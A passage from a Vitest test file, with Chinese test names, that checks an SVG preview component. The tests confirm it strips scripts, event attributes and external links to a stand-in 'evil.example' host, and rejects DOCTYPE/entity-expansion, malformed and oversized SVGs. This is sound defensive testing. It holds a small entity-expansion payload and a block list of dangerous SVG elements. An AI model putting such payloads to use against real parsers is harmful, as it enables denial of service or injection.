      expect(decoded).not.toContain('evil.example');
      expect(decoded).not.toContain('xml-stylesheet');
      expect(decoded).not.toContain('hidden-foreign');
      expect(decoded).not.toContain('evil-link');
      expect(decoded).not.toContain('xlink:href');
      expect(decoded).not.toMatch(/<script\b/i);

      const reparsed = new DOMParser().parseFromString(decoded, 'image/svg+xml');
      expect(reparsed.getElementsByTagName('parsererror').length).toBe(0);
      expect(reparsed.documentElement.localName).toBe('svg');
      expect(reparsed.documentElement.namespaceURI).toBe('http://www.w3.org/2000/svg');

      for (const forbidden of [
        'script', 'foreignObject', 'use', 'feImage', 'a', 'iframe', 'object', 'embed',
        'form', 'meta', 'base', 'link', 'animate', 'animateTransform', 'animateMotion', 'set', 'discard',
      ]) {
        expect(reparsed.getElementsByTagNameNS('*', forbidden).length, `不应残留 ${forbidden}`).toBe(0);
      }

      for (const el of Array.from(reparsed.querySelectorAll('*'))) {
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.toLowerCase().startsWith('on'), `不应残留事件属性 ${attr.name}`).toBe(false);
        }
      }

      const evilRect = reparsed.getElementById('evil-attrs')!;
      expect(evilRect).not.toBeNull();
      for (const attr of ['fill', 'stroke', 'filter', 'clip-path', 'mask', 'cursor']) {
        expect(evilRect.getAttribute(attr), `SVG ${attr} 外链/危险值必须剥离`).toBeNull();
      }
      expect(evilRect.getAttribute('style')).toContain('color:navy');
      expect(evilRect.getAttribute('style')).not.toContain('evil.example');

      expect(reparsed.getElementById('bad-img-ext')?.getAttribute('href')).toBeNull();
      expect(reparsed.getElementById('bad-img-svg')?.getAttribute('href')).toBeNull();
      expect(reparsed.getElementById('ok-img-png')?.getAttribute('href')).toBe(safePng);
      expect(reparsed.getElementById('safe-rect')?.getAttribute('fill')).toBe('url(#g1)');

      const styles = Array.from(reparsed.getElementsByTagName('style'));
      expect(styles).toHaveLength(1);
      expect(styles[0].textContent).toContain('fill: url(#g1)');
      expect(styles[0].textContent).not.toMatch(/@import|expression|evil\.example/i);
    } finally {
      createSpy.mockRestore();
    }
  });

  it.each([
    ['DOCTYPE 声明', '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg xmlns="http://www.w3.org/2000/svg"/>'],
    ['ENTITY 实体膨胀', '<!doctype svg [<!ENTITY lol "lol"><!entity lol2 "&lol;&lol;">]><svg xmlns="http://www.w3.org/2000/svg"><text>&lol2;</text></svg>'],
    ['损坏 XML', '<svg xmlns="http://www.w3.org/2000/svg"><rect></svg>'],
    ['非 svg 根节点', '<html><body>not svg</body></html>'],
    ['伪造 XHTML 命名空间 svg 根', '<svg xmlns="http://www.w3.org/1999/xhtml"><rect width="10" height="10"/></svg>'],
  ])('拒绝 %s，给出清晰失败回退与下载入口，不创建 blob: URL', async (_label, payload) => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    const onDownload = vi.fn();
    try {
      mount([{ id: 'svg-bad', name: 'bad.svg' }], async () => new Blob([payload], { type: 'application/octet-stream' }), { onDownload });
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      expect(document.querySelector('[data-file-preview="svg-bad"] img')).toBeNull();
      expect(document.body.textContent).toContain('预览未能打开');
      await act(async () => btn('下载原件').click());
      expect(onDownload).toHaveBeenCalledTimes(1);
    } finally {
      createSpy.mockRestore();
    }
  });

  it('超过 2 MiB 的 SVG（元数据 size 或实际 Blob 大小）拒绝在线解析并提供下载提示', async () => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    try {
      const loadMeta = vi.fn(async () => new Blob(['<svg/>']));
      const onDownload = vi.fn();
      mount([{ id: 'svg-meta-big', name: 'huge.svg', size: 2 * 1024 * 1024 + 1 }], loadMeta, { onDownload });
      await flush();

      expect(loadMeta).not.toHaveBeenCalled();
      expect(createSpy).not.toHaveBeenCalled();
      expect(document.body.textContent).toContain('2 MB');
      expect(document.querySelector('[data-file-preview="svg-meta-big"] img')).toBeNull();
      await act(async () => btn('下载原件').click());
      expect(onDownload).toHaveBeenCalledTimes(1);

      act(() => root.unmount());
      host.remove();
      host = document.createElement('div');
      document.body.append(host);
      root = createRoot(host);

      const bigBlob = new Blob([`<svg xmlns="http://www.w3.org/2000/svg"><text>${'a'.repeat(2 * 1024 * 1024 + 16)}</text></svg>`], { type: 'application/octet-stream' });
      mount([{ id: 'svg-blob-big', name: 'huge-blob.svg' }], async () => bigBlob, { onDownload });
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      expect(document.body.textContent).toContain('2 MB');
      expect(document.querySelector('[data-file-preview="svg-blob-big"] img')).toBeNull();
    } finally {
      createSpy.mockRestore();
    }
  });

  it('StrictMode 下 .svg 预览输出 data:image/svg+xml;base64，无空 src 且零 blob: URL', async () => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    const observedEmptySrc: string[] = [];
    const observer = new MutationObserver(() => {
      for (const node of document.body.querySelectorAll('img')) {
        const src = node.getAttribute('src');
        if (src === null || src === '') observedEmptySrc.push(node.tagName);
      }
    });
    observer.observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ['src'] });

    try {
      const blob = new Blob(['<svg viewBox="0 0 16 16"><circle cx="8" cy="8" r="6" fill="blue"/></svg>'], { type: 'application/octet-stream' });
      act(() => {
        root.render(
          <React.StrictMode>
            <FilePreview files={[{ id: 'svg-sm', name: 'icon.svg' }]} index={0} onIndex={() => {}} onClose={() => {}} load={async () => blob} />
          </React.StrictMode>,
        );
      });
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      expect(observedEmptySrc).toEqual([]);
      const img = document.querySelector<HTMLImageElement>('[data-file-preview="svg-sm"] img');
      expect(img).not.toBeNull();
      expect(img!.getAttribute('src')).toMatch(/^data:image\/svg\+xml;base64,/);
    } finally {
      observer.disconnect();
      createSpy.mockRestore();
    }
  });
});
